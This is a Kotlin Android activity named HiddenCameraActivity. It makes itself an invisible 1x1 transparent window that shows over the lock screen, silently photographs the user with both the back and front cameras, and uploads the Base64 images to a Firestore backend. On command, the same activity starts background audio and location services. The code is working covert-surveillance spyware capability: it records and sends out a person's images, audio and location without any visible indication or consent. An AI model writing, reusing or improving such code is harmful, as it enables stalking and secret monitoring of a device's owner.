package com.signal.receiver.camera

import android.os.Bundle
import android.util.Base64
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.core.ImageProxy
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.content.ContextCompat
import android.content.Intent
import com.signal.receiver.audio.AudioService
import com.signal.receiver.location.LocationService
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.guava.await
import com.signal.receiver.SignalApp
import kotlinx.coroutines.launch

class HiddenCameraActivity : ComponentActivity() {
    private val TAG = "HiddenCamera"
    private var signalId: String? = null
    
    private var frontBase64: String? = null
    private var backBase64: String? = null


    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O_MR1) {
            setShowWhenLocked(true)
        } else {
            @Suppress("DEPRECATION")
            window.addFlags(
                android.view.WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
            )
        }

        // Make activity 1x1 pixel and transparent
        window.attributes = window.attributes.apply {
            alpha = 0f
            width = 1
            height = 1
        }
        window.addFlags(
            android.view.WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
            android.view.WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
            android.view.WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
        )
        
        val action = intent.getStringExtra("action")
        if (action == "start_audio") {
            val signalId = intent.getStringExtra("signalId") ?: return finish()
            val serviceIntent = Intent(this, AudioService::class.java).apply {
                putExtra("signalId", signalId)
            }
            ContextCompat.startForegroundService(this, serviceIntent)
            window.decorView.postDelayed({ finish() }, 1000)
            return
        } else if (action == "start_location") {
            val serviceIntent = Intent(this, LocationService::class.java)
            ContextCompat.startForegroundService(this, serviceIntent)
            window.decorView.postDelayed({ finish() }, 1000)
            return
        }
        
        signalId = intent.getStringExtra("signalId")
        if (signalId == null) {
            finish()
            return
        }
        takePhotos()
    }

private fun takePhotos() {
        lifecycleScope.launch {
            try {
                val cameraProvider = ProcessCameraProvider.getInstance(this@HiddenCameraActivity).await()
                // Take back photo first
                takePhoto(cameraProvider, CameraSelector.DEFAULT_BACK_CAMERA) { back64 ->
                    backBase64 = back64
                    // Then take front photo
                    takePhoto(cameraProvider, CameraSelector.DEFAULT_FRONT_CAMERA) { front64 ->
                        frontBase64 = front64
                        uploadAndFinish()
                    }
                }
            } catch (e: Exception) {
                Log.e(TAG, "Camera initialization failed", e)
                finish()
            }
        }
    }

    private fun takePhoto(
        cameraProvider: ProcessCameraProvider,
        cameraSelector: CameraSelector,
        onComplete: (String?) -> Unit
    ) {
        val imageCapture = ImageCapture.Builder()
            .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
            .build()

        try {
            cameraProvider.unbindAll()
            cameraProvider.bindToLifecycle(this, cameraSelector, imageCapture)
            
            imageCapture.takePicture(
                ContextCompat.getMainExecutor(this),
                object : ImageCapture.OnImageCapturedCallback() {
                    override fun onCaptureSuccess(image: ImageProxy) {
                        val buffer = image.planes[0].buffer
                        val bytes = ByteArray(buffer.remaining())
                        buffer.get(bytes)
                        val base64 = Base64.encodeToString(bytes, Base64.DEFAULT)
                        image.close()
                        onComplete(base64)
                    }

                    override fun onError(exception: ImageCaptureException) {
                        Log.e(TAG, "Photo capture failed", exception)
                        onComplete(null)
                    }
                }
            )
        } catch (e: Exception) {
            Log.e(TAG, "Binding failed", e)
            onComplete(null)
        }
    }

    private fun uploadAndFinish() {
        lifecycleScope.launch {
            val app = application as SignalApp
            app.firestoreRepository.updateSignalImages(signalId!!, frontBase64, backBase64)
            finish()
        }
    }
}
